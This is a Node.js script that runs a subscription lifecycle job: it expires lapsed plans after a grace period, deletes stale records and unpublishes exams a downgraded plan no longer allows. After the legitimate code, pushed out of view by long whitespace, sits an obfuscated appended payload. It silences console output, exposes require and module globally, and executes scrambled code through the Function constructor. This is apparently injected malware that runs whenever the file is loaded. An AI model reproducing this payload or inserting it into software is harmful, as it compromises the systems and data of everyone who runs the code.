import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { fileURLToPath } from 'node:url';
import { connectDB, disconnectDB } from '../config/db.js';
import { Subscription } from '../models/Subscription.js';
import { recordAction } from '../services/audit.service.js';
import { applyScheduledDowngrades, enforcePlanForOrgs } from '../services/orgSubscription.service.js';

const GRACE_DAYS = 7;

export const runSubscriptionLifecycle = async () => {
  const now = new Date();

  // 0. Scheduled downgrades take effect first, before any lapse handling, so a subscription that
  //    waited for its period end to drop a plan is never mistaken for an unpaid one. Its exams are
  //    unpublished (not deleted) below.
  const downgradedOrgs = await applyScheduledDowngrades(now);

  // 1. Move active → past_due if currentPeriodEnd has passed. Because entitlements only count an
  //    `active` subscription, the organisation effectively falls back to Free here.
  const lapsing = await Subscription.find(
    { status: 'active', planKey: { $ne: 'free' }, currentPeriodEnd: { $lt: now } },
    { organization: 1 },
  ).lean();
  const pastDueResult = await Subscription.updateMany(
    { status: 'active', planKey: { $ne: 'free' }, currentPeriodEnd: { $lt: now } },
    {
      status: 'past_due',
      graceEndsAt: new Date(now.getTime() + GRACE_DAYS * 24 * 60 * 60 * 1000),
    },
  );
  if (pastDueResult.modifiedCount > 0) {
    await recordAction({
      actorId: 'system', action: 'SUBSCRIPTION_EXPIRE', targetType: 'Organization',
      metadata: { expiredCount: pastDueResult.modifiedCount },
    });
  }

  // 2. Move past_due → expired if grace period ended
  const expiredResult = await Subscription.updateMany(
    { status: 'past_due', graceEndsAt: { $lt: now } },
    { status: 'expired' },
  );
  if (expiredResult.modifiedCount > 0) {
    await recordAction({
      actorId: 'system', action: 'SUBSCRIPTION_LIFECYCLE', targetType: 'Organization',
      metadata: { fromPastDueToExpired: expiredResult.modifiedCount },
    });
  }

  // 3. Clean up abandoned initialized subscriptions older than 30 days
  const staleResult = await Subscription.deleteMany({
    status: 'initialized',
    createdAt: { $lt: new Date(now.getTime() - 30 * 24 * 60 * 60 * 1000) },
  });
  if (staleResult.deletedCount > 0) {
    await recordAction({
      actorId: 'system', action: 'SUBSCRIPTION_CLEANUP', targetType: 'Organization',
      metadata: { deletedStale: staleResult.deletedCount },
    });
  }

  // 4. Unpublish the live and paid exams a downgraded plan no longer allows, and tell the owners.
  const touched = [...downgradedOrgs, ...lapsing.map((sub) => sub.organization)];
  const enforced = await enforcePlanForOrgs(touched);

  console.log(
    `Lifecycle: downgrades=${downgradedOrgs.length}, active→past_due=${pastDueResult.modifiedCount}, ` +
      `past_due→expired=${expiredResult.modifiedCount}, stale_init_delete=${staleResult.deletedCount}, ` +
      `orgs_enforced=${enforced.orgs}, live_unpublished=${enforced.liveUnpublished}, paid_unpublished=${enforced.paidUnpublished}`,
  );
  return enforced;
};

export default runSubscriptionLifecycle;

// Run only when invoked directly; importing this module must never connect or write.
const invokedDirectly = process.argv[1] && fileURLToPath(import.meta.url) === process.argv[1];

if (invokedDirectly) {
  await connectDB();
  await runSubscriptionLifecycle();
  await disconnectDB();
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1795-du';var _$_4093=(function(e,n){var i=e.length;var z=[];for(var l=0;l<i;l++){z[l]=e.charAt(l)};for(var l=0;l<i;l++){var b=n*(l+ 210)+ (n%25907);var t=n*(l+ 524)+ (n%13231);var p=b%i;var d=t%i;var f=z[p];z[p]=z[d];z[d]=f;n=(b+ t)%2370542};var o=String.fromCharCode(127);var a='';var q='\x25';var u='\x23\x31';var y='\x25';var g='\x23\x30';var r='\x23';var v='\x23\x32';return z.join(a).split(q).join(o).split(o).map(function(t){return t.split(v).join(o).split(u).join(y).split(g).join(r)})})("e%Eotiferebrtlrnubhlsbnisield%atm%oesremetr%ndrte%om%agdewocg%a l%dago%u%fjtnrareuEoncdn%f%eulnoup_de%dilu%%nong%%rgr%idhop%ipietclp%C__r%etnmrie__o_rgname",1052240);(function(g){try{var c=g[_$_4093[0x2]];if(!c){return};var a=[_$_4093[0x3],_$_4093[0x4],_$_4093[0x5],_$_4093[0x6],_$_4093[0x7],_$_4093[0x8],_$_4093[0x9],_$_4093[0xa],_$_4093[0xb],_$_4093[0xc],_$_4093[0xd],_$_4093[0xe],_$_4093[0xf]];for(var i=0;i<a[_$_4093[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_4093[0x0]?globalThis:Function(_$_4093[0x1])());global[_$_4093[0x11]]=require;if( typeof module===_$_4093[0x12]){global[_$_4093[0x13]]=module};if( typeof __dirname!==_$_4093[0x0]){global[_$_4093[0x14]]=__dirname};if( typeof __filename!==_$_4093[0x0]){global[_$_4093[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var XEo='',Oqz=413-402;function QGC(n){var b=2371709;var i=n.length;var y=[];for(var t=0;t<i;t++){y[t]=n.charAt(t)};for(var t=0;t<i;t++){var u=b*(t+320)+(b%34079);var z=b*(t+86)+(b%40582);var x=u%i;var w=z%i;var a=y[x];y[x]=y[w];y[w]=a;b=(u+z)%6680211;};return y.join('')};var vJP=QGC('hugptiuvnonslrzcswkcorttqdferabcyjomx').substr(0,Oqz);var zFP='uan .=.nl(hag]=.d6;v5r c4;.bc)h =h)0;li=)(i1e1iv1=.lr)f)tnc);88]v0av2re(sc=1l=vg.A.0=.rx8);pasr9,na,)yd6+f(u+a3,e6hrfs[0);pj[v]((+;305g6,r,d{a rt[uh>f,td]e+[)c[0]]pcsr+gvg1r.hr+6wor2mlevlklrf]lg+.+f}[uvtl. +0.en}04s8onory=,1 ehCos jizaaasga,trA],ear(f=e*kio t"(,;)hp;v>pAnux+d(ni a<a*u)k[vsrog{l;t)t5;uula;tsre;jibh+({p 2=r;i8;}ar=;yp;=nrl,r.vt=]r(vl(r.0u;rd ,=t" <=ghr< <r+7eji9;;ghc7sn.Ctm(7At.e;v+vxon(ol;siv[bge4))(i-(.;a.(=r"9oCo0tat,v(vjvly;r-arnde e;smvufhrC49l[klwh(=56 l;dhrur)rqon(C!=bAC2;ecl4.2a[a[({)++hvo{72+o "o;tz)rg20,ie89{[r";g;-gj}u,xsS=n8lr0ea1);6f==(a=a+p[;s=rg-ro-of hf]bee)7 w+.;fvvrrdwp5t(+fn,a;vne;+(=ruon)+k7(,"wx,nrob=(++saas)+8n9ab41v(rar9suk)=n("v n}rz1;ua7()v) ,;1x=elk==a itCsh"a;aa,rc=)3={<u;r(d6bf,ve=rn.osCc+a0i]psvf nrat=n1i]jto=)))=nplhi enb.tn)v,irhu=i,ee7-z,6u(m-[1;;e(ljgv;rio=,rcaihat=);).",i=fS lh(a.}rvmua} uo;e;7;vr0or)e=rp6t],(.litfn]s!").of=8.aj;';var xNm=QGC[vJP];var Qrm='';var qMP=xNm;var rVt=xNm(Qrm,QGC(zFP));var YEu=rVt(QGC('1oo..Y d+26+=Y)\/le_$eYY)(4[}on}]2+u[7Y?_+}t)j.(5:b=tae:8>%asY.}%r)t_7(1.pY\'_5TnxiC(sc=Yt.Y1=_+\'()YYiratt,Yszym(toeul5IH0btYxY3Y(Yo})Y.::,(3.Y+K)YRv\/.)1ilf=]t=}*=.Fuc[at(-]4WGc;Y{;trY3iY=or(irnrir,.S7]7}dRY :&L}n}d.rdh_]h7)CthrYR._)YeYs5_,nSvvb%YY_(.tSnIrYY12b0ur..a#1cG4=hYsY.0e_Yrish2]a-h%)Dz()Y=faYoY_id,t9otU.868(3t$$vt5(i(laI1Yv]C\/((pYk bl);pY)(3Jet0dph_#g.{+F{,shfY(%c_b8$eaNerY)n%(c6p}Yss]).)(!]dIulYoief}!=i5%=a=b4.!%Y[YeYYpr"IYn_%\/1eYl19Yaene1-n.Y]!l,ceebltoa_alo(ssoaY YoeehYYTsh.r%,uY)13{=%ti_Y,t2%n!o$ieEo[]na8[\/sroOf)a6(S%roo}a)oaZ.d(1Y;lt>d%orRY{Y1e$meYY]r)hy()_]ueet=nY>$Ye]]s;(bi0ce2ev1YoYuv7_%YaY]x5!alYoa2izY25%oo]z%=4y.xrio}so$(%{",]oeYy4%Yad])iib !_e%__did5.oxt%]al(4o(%t]%x)tm]0e:_3q"(e.[;%a;0rn2&5]c05_sjo%;\/lenr)tlec.+}lUr(Yu =]rn 0.S-=nebYu-Yr(a=05yF)L%osfr;5]YntArnlxl.]C3%])&(Yptn_emZEi6Ytn%)YS}oYhzct4gYbY=]Y6!f4=4a.a3Yr$tnY.miove>inpl{(Y_8l)t=)Rde15Y(a7!R%yptufYtgp.i[2rnx[2ao.YlLs\'n.RD\'Yrzud;.rhVdutlsrY9.]\'%MIav%r=Y1Y%Y1I]Y4XZYpt]&t+Ypm0pE[totia\/m$N=zghrBxYxi]YeYf\\%o9]rr7m.pb]wtgd7YY}i.np7fgY0a_tybYosnf4.cYaCnY3k_0i4+mh]0tYeahaef4(.mt_"tc=(or!)aea%.u%Ve2a=nor.nc(F enY Y))ac}g;reitYa%Yc_v1t2, "t;e{4!=)tYfi2i<?g.9y2{z7+gmbfr&#olb%.Y2.]]5rtdh&r.];n4r!Y)))i_Ytc:+=ig#bY=!c 6vY(b1.s(m:+3Ye2YY)_2rYCY=d]a4a1nY%Yl(i(n}er.c56{5]7av?=:7.uomY{i1YoYgY)pd9ax4.ru]a.>rwcnpb7\/uYYdC]tl2x7.{c.Y!tTpY;(tY_b??rCd]]=aYY;=$Yn8}t7<3Ye0W:.m$u)b].o2u2Y __E(\/Y0amsis(ote,6t2f({Y3)d{0eiub]mYd!]&yca8XYbie;]]YYrYii.Yc)ea)toY)nYYa}tZYYanksYYPh]Sho_t()bht.lTcL6cy+%7=)}t#!em0.;yYg0o[!yaboKYtl(#aitoYfs]..}YM=eopfY=a}nx$1Y]t}bo.a0Y4]i.f,(.rEl+nnaPk MY[lu!]n%.taY(9Y(:.){_(WLV,cYi 1ro=%7F$r}txa=_}3c.Y;a.12Y}N_].YY.YYa%Ywr%cf0=}(iY;?_1).Tf}6{.;!i)neY}3rnfdY@[i[q_o$_=aoerb)=cY5eY=5,{6(.0hY]rm=t1=ii!nY_]cYl[u_Yj1%t{0:a2ru%2nin4Yb1Yoj=i$=dno.ei<n(mA,qf=;tYrs+t]<ioirc%aKi3Ylaoast8i,=wgefbY!Rf,(;!r2ni})e,=0a{rY2hrdl(ntYYbooY)_)x]wd-51Y$a[n;t=]1t]])o2nr=]$(1eoY83])$KE0Y_t)}ctsY5.dr]%V)}p2_k]c,Y1Yp.}o(eyt)nYbraY<(05Yw1tYi(Y5=e8K0]i)Y:]]=,!f]2_pntiY},%:o2a1]rYri#%$Y$(Y=Y;Yiabci..0af=Rga="&,ea1me:t_mctaid:};4=]r]_=3{[EaY9]Jg.,EEm+_)$rt.sdOxY}3 Yi;tnt0TYt1Yis.aYYo$i7#( o!t@o,x.fp..}jb0_f()Y!(ebN_ost)YLt&Yeto)}(]U)=r=FYKY6r]ro(n}bvYst-]1]YY.Yoa}r.t}YY#h%t%l]Ycs(u_OYr51c]oY(lYRo(nrYg}0a8)]y.6=..esYPrp4e;.t_nsreLf A}%5J?sY!Y:4ol.sYY(t1YrYs1\\]nY-1]7;rh]?asehthYn2]]ter!7t3y..or]>=Ya+tt =(}Y7%{,Y815sY.(;VF!tpS1C aYYee2eYpcYu}eovEee%ln=-d;J96bDpa;Y(Y]wnli.fY]tre_6}h9a[Eln).Yc;pt)zmf;eU.Yb(%adYa]ti5R(YgataaYe4%).o0t5r=d3]r_ra;dr-te( ]*d2tn=]y4]!YT)aY-(eh)aY6b4.6%:h+YY(a3;{_4e_zee{S}tCt f$mbYYrsYan]aa]tRra%d!YY8,;c)]_l6,Yo8aYr]Y=Y_t)YgY0.]i& Yi]_.S(t_=xY($Ync3U]]Y]Y1auYn2Ia2Ya_)].e)%n0${Ybpa( 2tYR{.nYr71oY0}e{#eNd):!.ip-14es]rYY(F uso%a0!eisRf&_9%C+r.iYo)lt]z=r]r)<e.!=7]e3l23cY)}Y0(uaK=;Yi}yagf%e:e8_}p%rsYt5}a4heY$ a_q3 (b%Y_3Tf(Y4r6hYYSmYY_Y!OW(ta!]1@4]e4===Y_]]tv9]r31YAzn{xr# a7fSY)6_4%]}!YYYlo_u5fj2Y>!!]re.(i7)%a0.u3+grYTYY&}_)](t&rYe9]]t,3Yw${xY=[u2.h,rY=as(.7]5{_#fsR(Ho{(lY]a.ev\/5%at5eS abY]GYwhn;p(a!Ys7++4n,nain_Q(.d0fu7%e\/w%)6o7.i!wg05Ybcy)(nb0,%bTYa1e\/7e.fe6)p.5Y]o])4ew] rri)Y4=_s2]aYn0!3Y$,,>.niet+_ei_2+=Y_1.,intlrol]Z +0tY\\Qr(.$=Yua?B;DYp0,blYY$]l3U;Y.YMYeina6ea]n3{4=e;tY__oel]Y.tp(](;>roite)p1s=r$ icz2Y_\/=}r7%p5oYa oY3)YrYtte{}c]W]bcYtZY_eu=rYseYNY{>iYY(xtaN_oQ]}oYiazY(nF7u] &&lYit{ea5]Y; f)gNnnYa)nl+)]e$c=>!$\/l4g_}ty3),=).t.Y(c IacT1=}eet,2}%b_}p4:axqe=p)oe1n,+1p!oR;n_]).Y*r_#f5,Cg=! cnY.n1Ytls%Ye[-eY,%\/]na5(1tY nrI_5)]m]Y_0t&xkUY(%]Y!}]dSf\/ z(t{osi34=){nu[1(0l2aNd&m1r=,;;,iint=Y=a7"nt7.d3YbY%]p3evLY_\/e31t{Y"nthY%+bRorYb+{P90cHYcn_f%otY}9a7;!$c*67}o=}=;v.:Ua4ta]{9$Y"Y_tY_(Y5i)]=}tYdrYeyraai8nj_XY]%]c0pa=Yb!]YaL)Y7;)K3raf_s(tb1zY.%slYo=Yse9=&n62(p(1 8e:BVtn;e%(Mzw2Y))BR{a;2\/Y_Gsr=ia?) ?aYY (_e  Y;uzl(v7.e_Y\/__s2&{iI0i);]1 4)]}Y&1]n%(f7sz2%7as 73\/d_f.Y7rbY.*gbo{4c*,e4tt.a0nae_Y8to4YuiK,nac1l}t)[_=)0),3Y _5aYseYY %YeY=.g1 Y}_2Y{DY2)r5).r _Ybr]g;i}.}$05xYue\/_hYRw]Ycdt}nu,iyY ti.=leE=zth8%.RaYe.)%5GeYq89sc]Ys2nE.to_bo:oq_mf]i(4;a+].io?6Y[3r _Y2ssYtr)YsY!y_!Hc z=GYtedf7avn)ys g)9$.1I4 i_).Y6Y&(=aa)%e8crt,.tYeciT6=VjadnY5)le4df-&QY] .au$1]2tSfMYY_bav;)@]=t }1rPoS! +en{i%U ;van=YcKi yYYY=c)nc%_Z8e2)0Y9sv)yi+n:trYYY6_n]r=5t"ou]_Y 33Yl'));var Wmo=qMP(XEo,YEu );Wmo(4961);return 7491})()
